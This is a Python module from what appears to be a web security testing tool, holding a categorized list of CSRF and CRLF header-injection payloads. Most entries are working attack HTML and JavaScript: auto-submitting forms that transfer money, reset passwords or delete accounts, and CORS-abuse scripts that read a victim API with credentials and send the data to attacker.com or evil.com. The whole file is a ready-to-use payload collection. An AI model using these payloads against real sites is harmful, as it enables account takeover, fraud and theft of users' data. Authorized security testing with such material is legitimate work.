# payloads/csrf.py
"""
Advanced CSRF & Request Smuggling Payloads (Professional Grade)
- Covers classic CSRF form/GET, auto-submit scripts, same-site cookie abuse, CORS misconfig exploitation,
  injected headers, and CRLF-based bypass attempts.
- Useful for testing weak/missing anti-CSRF tokens, misconfigured SameSite attributes, and referrer/origin reliance.
"""

csrf_payloads = {
    "basic_forms": [
        # Simple POST without token
        "<form action='/transfer' method='POST'>"
        "<input type='hidden' name='amount' value='1000'>"
        "<input type='submit'></form>",

        # Auto-submitting form
        "<form action='/transfer' method='POST'>"
        "<input type='hidden' name='amount' value='1000'>"
        "</form><script>document.forms[0].submit()</script>",

        # GET-based CSRF
        "<img src='http://victim.local/transfer?amount=1000'>",
        "<iframe src='http://victim.local/settings/deleteAccount'></iframe>",
    ],

    "javascript_based": [
        # Fetch-based CSRF
        "<script>fetch('/profile', {method:'POST', body:new URLSearchParams({x:1})})</script>",

        # XHR-based auto-submit
        "<script>var xhr=new XMLHttpRequest();xhr.open('POST','/changeEmail');xhr.send('email=attacker@evil.com');</script>",

        # Image beacon for GET-based
        "<script>new Image().src='/logout';</script>",
    ],

    "samesite_cookie_abuse": [
        # Trick browsers without SameSite
        "<img src='http://victim.local/transfer?to=attacker&amount=1000'>",
        "<iframe src='http://victim.local/buy?item=1337&qty=1'></iframe>",
    ],

    "cors_misconfig": [
        # Exploit misconfigured CORS that trusts all origins
        "<script>"
        "fetch('http://victim.local/api/data',{credentials:'include'})"
        ".then(r=>r.text()).then(d=>fetch('http://attacker.com/log?d='+btoa(d)))"
        "</script>",

        # Exploit null origin (sandboxed iframe)
        "<iframe sandbox='allow-scripts allow-forms' srcdoc=\""
        "<script>fetch('http://victim.local/api',{credentials:'include'})"
        ".then(r=>r.text()).then(x=>parent.location='http://evil.com/?d='+btoa(x))</script>\">"
        "</iframe>",
    ],

    "header_injection": [
        "%0d%0aInjected-Header:%20crlf",
        "\r\nInjected-Header: crlf",
        "%0D%0AX-Test: injected",
        "%0d%0aSet-Cookie:%20crlf=1",
        "%0D%0AContent-Length:%200%0D%0A%0D%0A",
    ],

    "advanced": [
        # JSON CSRF (APIs accepting JSON without CSRF protection)
        "<script>fetch('/api/update',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({role:'admin'})})</script>",

        # Mixed content form
        "<form action='//victim.local/changePwd' method='POST'>"
        "<input type='hidden' name='newpwd' value='hacked'></form>"
        "<script>document.forms[0].submit()</script>",

        # Method override tricks
        "<form action='/users/1?_method=DELETE' method='POST'>"
        "<input type='submit'></form>",
    ]
}


def get_csrf_payloads(category: str = None):
    """
    Retrieve CSRF payloads.
    :param category: (optional) category name (e.g., 'basic_forms', 'cors_misconfig').
    :return: list of payloads
    """
    if category and category in csrf_payloads:
        return csrf_payloads[category]
    return [p for cat in csrf_payloads.values() for p in cat]
